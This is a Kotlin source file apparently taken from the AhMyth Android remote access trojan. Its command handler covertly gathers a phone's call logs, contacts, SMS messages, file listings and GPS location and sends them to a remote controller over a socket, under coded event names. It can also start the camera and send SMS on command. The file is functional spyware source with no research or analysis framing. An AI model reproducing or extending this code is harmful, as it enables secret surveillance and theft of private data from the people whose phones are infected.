package ahmyth.mine.king.ahmyth

import android.util.Log
import io.socket.client.Socket
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import org.json.JSONArray
import org.json.JSONObject

object CommandHandler {

    private fun getSocket(): Socket? = ConnectionManager.getSocket()

    fun sendCameraList() {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                LogUtils.d("CommandHandler", "sendCameraList", "Sending camera list request")
                val cameraManager = CameraManager(ConnectionManager.getContextOfApplication()!!)
                val cameraList = cameraManager.findCameraList()
                if (cameraList != null) {
                    val socket = getSocket()
                    socket?.emit("x0000ca", arrayOf(cameraList))
                    LogUtils.i("CommandHandler", "sendCameraList", "Camera list sent successfully")
                } else {
                    LogUtils.w("CommandHandler", "sendCameraList", "Camera list is null")
                }
            } catch (e: Exception) {
                LogUtils.e("CommandHandler", "sendCameraList", "Error sending camera list", e)
            }
        }
    }

    fun startCamera(cameraId: Int) {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                LogUtils.d("CommandHandler", "startCamera", "Starting camera with ID: $cameraId")
                val cameraManager = CameraManager(ConnectionManager.getContextOfApplication()!!)
                cameraManager.startUp(cameraId)
                LogUtils.i("CommandHandler", "startCamera", "Camera started successfully")
            } catch (e: Exception) {
                LogUtils.e("CommandHandler", "startCamera", "Error starting camera", e)
            }
        }
    }

    fun sendCallsLogs() {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                LogUtils.d("CommandHandler", "sendCallsLogs", "Sending call logs")
                val calls = CallsManager.getCallsLogs()
                val socket = getSocket()
                socket?.emit("x0000cl", arrayOf(calls))
                LogUtils.i("CommandHandler", "sendCallsLogs", "Call logs sent successfully")
            } catch (e: Exception) {
                LogUtils.e("CommandHandler", "sendCallsLogs", "Error sending calls logs", e)
            }
        }
    }

    fun sendContacts() {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                LogUtils.d("CommandHandler", "sendContacts", "Sending contacts list")
                val contacts = ContactsManager.getContacts()
                val socket = getSocket()
                socket?.emit("x0000cn", arrayOf(contacts))
                LogUtils.i("CommandHandler", "sendContacts", "Contacts sent successfully")
            } catch (e: Exception) {
                LogUtils.e("CommandHandler", "sendContacts", "Error sending contacts", e)
            }
        }
    }

    fun sendSms(phoneNo: String, message: String) {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                LogUtils.d("CommandHandler", "sendSms", "Sending SMS to $phoneNo")
                val sent = SMSManager.sendSMS(phoneNo, message)
                val socket = getSocket()
                socket?.emit("x0000sm", arrayOf(JSONObject().put("sent", sent)))
                LogUtils.i("CommandHandler", "sendSms", "SMS sent, result: $sent")
            } catch (e: Exception) {
                LogUtils.e("CommandHandler", "sendSms", "Error sending SMS", e)
            }
        }
    }

    fun sendSmsList() {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                LogUtils.d("CommandHandler", "sendSmsList", "Sending SMS list")
                val smsList = SMSManager.getSMSList()
                val socket = getSocket()
                socket?.emit("x0000sm", arrayOf(smsList))
                LogUtils.i("CommandHandler", "sendSmsList", "SMS list sent successfully")
            } catch (e: Exception) {
                LogUtils.e("CommandHandler", "sendSmsList", "Error sending SMS list", e)
            }
        }
    }

    fun sendFileList(path: String) {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                LogUtils.d("CommandHandler", "sendFileList", "Sending file list for path: $path")
                val fileList = FileManager.walk(path)
                val socket = getSocket()
                socket?.emit("x0000fm", arrayOf(fileList))
                LogUtils.i("CommandHandler", "sendFileList", "File list sent successfully")
            } catch (e: Exception) {
                LogUtils.e("CommandHandler", "sendFileList", "Error sending file list", e)
            }
        }
    }

    fun sendLocation() {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                LogUtils.d("CommandHandler", "sendLocation", "Sending location")
                val locManager = LocManager(ConnectionManager.getContextOfApplication()!!)
                val location = locManager.getLocation()
                val json = JSONObject()
                if (location != null) {
                    json.put("enable", true)
                    json.put("lat", location.latitude)
                    json.put("lng", location.longitude)
                } else {
                    json.put("enable", false)
                }
                val socket = getSocket()
                socket?.emit("x0000lm", arrayOf(json))
                LogUtils.i("CommandHandler", "sendLocation", "Location sent successfully")
            } catch (e: Exception) {
                LogUtils.e("CommandHandler", "sendLocation", "Error sending location", e)
            }
        }
    }
}